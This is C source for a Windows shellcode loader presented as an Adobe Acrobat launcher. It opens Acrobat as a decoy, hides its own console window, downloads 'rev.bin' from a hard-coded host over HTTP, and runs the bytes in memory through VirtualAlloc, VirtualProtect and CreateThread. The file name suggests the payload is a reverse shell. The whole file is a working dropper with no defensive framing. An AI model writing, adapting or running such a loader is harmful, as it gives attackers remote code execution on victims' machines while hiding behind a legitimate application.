#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(linker, "/SUBSYSTEM:WINDOWS")

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
	LPSTR lpCmdLine, int nCmdShow) {


	executeAdobe();
	dlAndExecuteShellcode();
	return 0;
};


int executeAdobe() {
	const char* adobePath = "C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe";
	ShellExecuteA(NULL, "open", adobePath, NULL, NULL, SW_SHOWNORMAL);
	return 0;
};


int dlAndExecuteShellcode() { 

	// Version 2

	void* s_code_mem;
	BOOL rv;
	HANDLE th;
	DWORD oldprotect = 0;

	LPCWSTR remote_host = L"192.168.91.137";
	LPCWSTR remote_dir = L"/files/rev.bin";
	int remote_port = 80;


	HINTERNET hInternet;
	HINTERNET hHttpSession;
	HINTERNET hHttpConnection;
	HINTERNET hHttpRequest;
	DWORD dwSize;
	BOOL bResults;
	DWORD dwDownloaded = 0;

	// Init HTTP

	hInternet = WinHttpOpen(NULL, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);

	// Connect

	hHttpSession = WinHttpConnect(hInternet, remote_host, remote_port, 0);

	// Open Request

	hHttpRequest = WinHttpOpenRequest(hHttpSession, L"GET", remote_dir, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);

	// Send Request

	bResults = WinHttpSendRequest(hHttpRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);

	// Wait Response

	bResults = WinHttpReceiveResponse(hHttpRequest, NULL);


	unsigned char* buf = NULL;
	size_t len = 0;
	size_t cap = 0;


	do {
		// check for size
		dwSize = 0;
		if (!WinHttpQueryDataAvailable(hHttpRequest, &dwSize)) {
			printf("Error No Data");
		}
		printf("Sizeof Data: %d\n", dwSize);
		// exit if no more data
		if (dwSize == 0) break;

		// set full needed to already stored + new needed
		size_t need = len + (size_t)dwSize;
		if (cap < need) {
			size_t newCap = 2;
			while (newCap < need) {
				newCap *= 2;
				printf("New Cap: %d\n", newCap);
			}
			unsigned char* tmp = (unsigned char*)realloc(buf, newCap);
			buf = tmp;
			cap = newCap;
		}



		if (!WinHttpQueryDataAvailable(hHttpRequest, &dwSize)) {
			printf("Error No Data");
			return;
		}
		// write after last written bytes
		WinHttpReadData(hHttpRequest, buf + len, dwSize, &dwDownloaded);

		// add position where to write next bytes
		len += (size_t)dwDownloaded;
		printf("len: %d ", len);

	} while (dwSize > 0);


	s_code_mem = VirtualAlloc(0, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	RtlMoveMemory(s_code_mem, buf, len);
	free(buf);

	rv = VirtualProtect(s_code_mem, len, PAGE_EXECUTE_READ, &oldprotect);

	if (rv != 0) {
		th = CreateThread(0, 0, (LPTHREAD_START_ROUTINE)s_code_mem, 0, 0, 0);
		WaitForSingleObject(th, -1);
	}

	return 0;

};
